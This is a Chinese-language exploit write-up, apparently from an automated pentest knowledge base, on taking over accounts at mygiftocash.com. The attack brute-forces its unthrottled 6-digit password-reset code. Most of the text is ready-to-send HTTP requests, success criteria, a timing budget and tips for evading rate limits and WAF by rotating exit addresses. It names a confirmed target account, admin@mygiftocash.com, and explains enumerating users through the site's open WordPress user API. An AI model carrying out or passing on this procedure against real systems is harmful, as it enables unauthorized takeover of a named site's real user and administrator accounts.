# mygiftocash.com /reset-password/ 6 位邮件验证码零防爆破 → 任意已知邮箱账户接管

> 两次独立实测均成立：task#33（finding_id=193）与 task#39（finding_id=226，同日复测漏洞仍在）。

## 适用面 / 指纹
- WordPress 站点，自定义找回密码通道 `/reset-password/`：两步表单 `action=request_reset`（发起）→ `action=confirm_reset`（验证码+改密），隐藏字段 `gifto_reset_nonce`。
- 指纹：GET /reset-password/ 返回 200，页面含 `<input type=hidden name=gifto_reset_nonce value=...>` 与 `action=request_reset`。
- 同类适配：任何「邮箱 + 6 位数字重置码 + confirm 端点」的自定义 OTP/重置码流程，先按 Step3 做零防爆破判定再谈利用。

## 前置条件
1. 无需登录、无需 Cookie、无 Turnstile：nonce 为页面静态匿名值（两次实测分别为 5b60618ca9 / 6ff76a1667——部署期稳定但会轮换，每次从当次 GET 响应现取）。
2. 已知受害者邮箱（该站 /wp-json/wp/v2/users 匿名可读泄露用户名可拼邮箱；admin@mygiftocash.com 已由 request_reset 进 step2 确认为注册账号——现成接管目标）。
3. 一个可收信邮箱（mail.tm / fldubai.com 等临时邮箱）仅用于先建「正确码基线」验证通道可用性；正式打受害者不需要收信。

## 复现 / 利用步骤
### Step 1 匿名取 nonce
```
GET https://mygiftocash.com/reset-password/
```
→ 200，提取 `gifto_reset_nonce`（实测值见前置条件）。

### Step 2 request_reset：为受害者邮箱建立待验证记录（不绑会话/归属，无限速）
```
POST https://mygiftocash.com/reset-password/
Content-Type: application/x-www-form-urlencoded

action=request_reset&gifto_reset_nonce=<现取>&user_email=<victim_or_own>&_wp_http_referer=/reset-password/
```
→ 200（~420KB）返回 Step2 表单：`name=reset_code`(6 位)、`action=confirm_reset`、隐藏 `reset_email=<原样回显>`、`new_password`。
注意：不校验邮箱归属当前会话；未注册邮箱回 `No account found with this email address.`、已注册才进 step2（差分账号枚举 oracle，见库内条目 mygiftocash-reset-password-request-reset-账号存在性差分枚举-oracle）；待验证码 TTL 30 分钟；两次实测连发多次均正常发新码（无限速），可随时重建待验证记录、刷新 TTL。

### Step 3 confirm_reset 零防爆破判定（先判定再利用）
同一待验证记录上重复 N 次（两次实测 N=30；task#39 为 30 并发）：
```
POST https://mygiftocash.com/reset-password/
Content-Type: application/x-www-form-urlencoded

action=confirm_reset&gifto_reset_nonce=<现取>&reset_email=<同邮箱>&reset_code=<随机6位>&new_password=Passw0rd!&new_password_confirm=Passw0rd!&_wp_http_referer=/reset-password/
```
判据（全部成立 = 零防护，可枚举）：
- 每次均 HTTP 200（task#33 串行：长度 415950~415954；task#39 30 并发：全部 200，wall=4.66s ≈ 6.4 req/s），回显恒为 `Reset Failed / Invalid reset code. Please try again.`
- 无 attempt 计数 / 无 "N attempts left"、无 429、无验证码、无 Cookie/会话依赖、无锁定；耗时稳定不随序号递增。
- 30 连错之后提交正确码仍 200→302 成功 → 错码不作废待验证码。

### Step 4 枚举命中 → 账户接管
在 000000–999999 空间枚举（request_reset 后尽快跑，30min TTL）。命中判据：
`HTTP 302 Location: https://mygiftocash.com/user-dashboard/` + `Set-Cookie: wordpress_logged_in_*`
= 密码已被改为 new_password 且直接下发登录态，账户接管完成；受害者邮箱同时收到 "Password Changed" 邮件。

## 实测速率与时间预算（task#39 并发实测）
- 30 并发错码 wall=4.66s → ~6.4 req/s（curl + python requests 经平台代理直连，未触发任何风控）。
- 10^6 码空间按此速率全空间穷举约 43–46 小时；单个 30min TTL 窗口可发 ~1.1 万发 → 单窗期望命中率 ~1.1%。
- request_reset 无限速 → 枚举窗口可无限续期；多出口/更高并发并行可把总时长压进小时级。

## 关键判据 / 对照实验
- 一次性：正确码成功使用后重放 → `Reset session expired. Please start over.`（码会作废，但**错码不作废**——防护完全不对称）。
- 码按 email 绑定：自有有效码配他人 reset_email → `Invalid reset code`（不能换绑，task#39 用 acct 码配 admin@mygiftocash.com 复现）；该统一回显同时可用来探测任意邮箱当前是否存在待验证记录。
- request_reset 无限速 → 可为任意已知邮箱反复重建 10^6 空间的待验证记录。

## 失败常见原因
- nonce 失效/带了会话：nonce 本是页面静态值；若目标后续随机化，从当次 GET /reset-password/ 响应现取即可（两次实测值不同即为轮换证据）。
- 出现 429 / "attempts left" / Turnstile → 目标已加防爆破，立即停止枚举。
- 回显 `Reset session expired` → 30min TTL 过了，重跑 request_reset 重建记录再继续。
- `new_password` 与 `new_password_confirm` 必须填且一致，否则表单校验先拦，别误判为码错。
- WAF/CF 对高频 POST 拦截 → 降速或轮换出口（实测 30 并发未触发）。

## 备注
- 该站 /wp-json/wp/v2/users 匿名可读，用户名可直接拼邮箱扩大受害者面。
- admin@mygiftocash.com 为已确认注册账号（request_reset 可进 step2），对该邮箱持续枚举即构成现实接管路径。
- 时间预算按 10^6/2 期望命中次数与 TTL 窗口规划并发（实测速率见上节），多出口并行可压缩到小时级。